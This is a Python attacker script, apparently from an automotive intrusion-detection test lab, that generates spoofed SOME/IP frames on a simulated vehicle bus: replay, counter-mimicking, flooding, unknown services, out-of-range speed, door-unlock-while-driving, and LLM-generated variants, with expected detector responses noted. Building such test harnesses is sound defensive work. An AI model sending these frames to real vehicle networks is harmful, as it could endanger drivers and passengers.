#!/usr/bin/env python3
"""Attacker on the simulated SOME/IP bus (requirements SIM-2, SIM-3).

  attacker.py --mode replay|mimic|flood|unknown|range|unlock-while-driving
              [--src 10.0.0.66] [--dst 10.0.0.2[:30509]] [--count N]
              [--ecu-state /tmp/ecu_state.json] [--from-capture frames.jsonl]
  attacker.py --ai-variants variants.jsonl [--src ...] [--dst ...]

Use --src 10.0.0.66 for an outsider (expect SPOOFED_SOURCE and a pf ban), or the
ECU's own address (10.0.0.20, or 127.0.0.1 on a host run) to model source
spoofing (expect REPLAY/TIMING/RATE/... and a flag, never a ban).
"""
import argparse
import json
import os
import random
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import someip  # noqa: E402
import simnet  # noqa: E402

CA = someip.CLIENT_ATTACKER
MODES = ("replay", "mimic", "flood", "unknown", "range", "unlock-while-driving")


def replay(ids, count, capture=None):
    """Old frames: recorded ones if given, else speed frames stuck at counter 1."""
    if capture:
        with open(capture, encoding="utf-8") as f:
            recorded = [bytes.fromhex(json.loads(line)["payload_hex"]) for line in f if line.strip()]
        for i in range(min(count, len(recorded))):
            yield 20, recorded[i]
        return
    svc, m = ids["vehicle_speed"]
    for _ in range(count):
        yield 20, someip.build(svc, m, CA, 1, someip.u16_payload(600))


def mimic(ids, count, next_session=None):
    """Plausible speed values with the ECU's next counters, but too fast (every 8 ms)."""
    svc, m = ids["vehicle_speed"]
    sess = next_session if next_session is not None else random.randint(1, 60000)
    for i in range(count):
        yield 8, someip.build(svc, m, CA, sess + i, someip.u16_payload(600 + random.randint(-15, 15)))


def flood(ids, count):
    svc, m = ids["vehicle_speed"]
    for i in range(count):
        yield 1, someip.build(svc, m, CA, 1 + i, someip.u16_payload(600))


def unknown(ids, count):
    for i in range(count):
        yield 50, someip.build(0x9999, 0x0001, CA, 1 + i, b"\x00\x00\x00\x00")


def out_of_range(ids, count, start_session=1):
    svc, m = ids["vehicle_speed"]
    for i in range(count):
        yield 50, someip.build(svc, m, CA, start_session + i, someip.u16_payload(5000))   # 500 km/h


def unlock_while_driving(ids, count, start_session=1):
    svc, m = ids["door_unlock"]
    for i in range(count):
        yield 600, someip.build(svc, m, CA, start_session + i, b"\x01")


def ai_variants(path):
    """Frames an LLM generated offline: one JSON object per line."""
    with open(path, encoding="utf-8") as f:
        for line in f:
            if not line.strip():
                continue
            v = json.loads(line)
            yield (int(v.get("delay_ms", 20)),
                   someip.build(int(str(v["service"]), 0), int(str(v["method"]), 0), CA,
                                int(v.get("session", 1)), bytes.fromhex(v.get("payload_hex", ""))))


def make(mode, ids, count, ecu_state=None, capture=None):
    nxt = None
    if ecu_state:   # continue the ECU's counters so freshness passes and the deeper checks fire
        with open(ecu_state, encoding="utf-8") as f:
            nxt = int(json.load(f)["session"]) + 1
    if mode == "replay":
        return replay(ids, count, capture)
    if mode == "mimic":
        return mimic(ids, count, nxt)
    if mode == "flood":
        return flood(ids, count)
    if mode == "unknown":
        return unknown(ids, count)
    if mode == "range":
        return out_of_range(ids, count, nxt or 1)
    if mode == "unlock-while-driving":
        return unlock_while_driving(ids, count)
    raise ValueError(mode)


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--mode", choices=MODES)
    g.add_argument("--ai-variants", metavar="FILE.jsonl")
    ap.add_argument("--src", default="", help="source IP to bind (10.0.0.66 outsider, 10.0.0.20 spoofed ECU)")
    ap.add_argument("--dst", default="127.0.0.1", help="vehicle host[:port]")
    ap.add_argument("--count", type=int, default=None, help="frames to send (default depends on mode)")
    ap.add_argument("--ecu-state", help="ecu_sim --state-file, for mimic")
    ap.add_argument("--from-capture", help="ecu_sim --record file, for replay")
    ap.add_argument("--rules", default=someip.DEFAULT_RULES)
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args(argv)

    ids = someip.load_ids(a.rules)
    if a.ai_variants:
        gen, label = ai_variants(a.ai_variants), "ai-variants"
    else:
        default_count = {"flood": 1000, "mimic": 200, "unlock-while-driving": 3}.get(a.mode, 20)
        gen, label = make(a.mode, ids, a.count or default_count, a.ecu_state, a.from_capture), a.mode
    n = simnet.run(gen, a.src, someip.parse_hostport(a.dst), a.verbose)
    print(f"attacker[{label}]: sent {n} frames from {a.src or 'any'} to {a.dst}", file=sys.stderr)


if __name__ == "__main__":
    main()
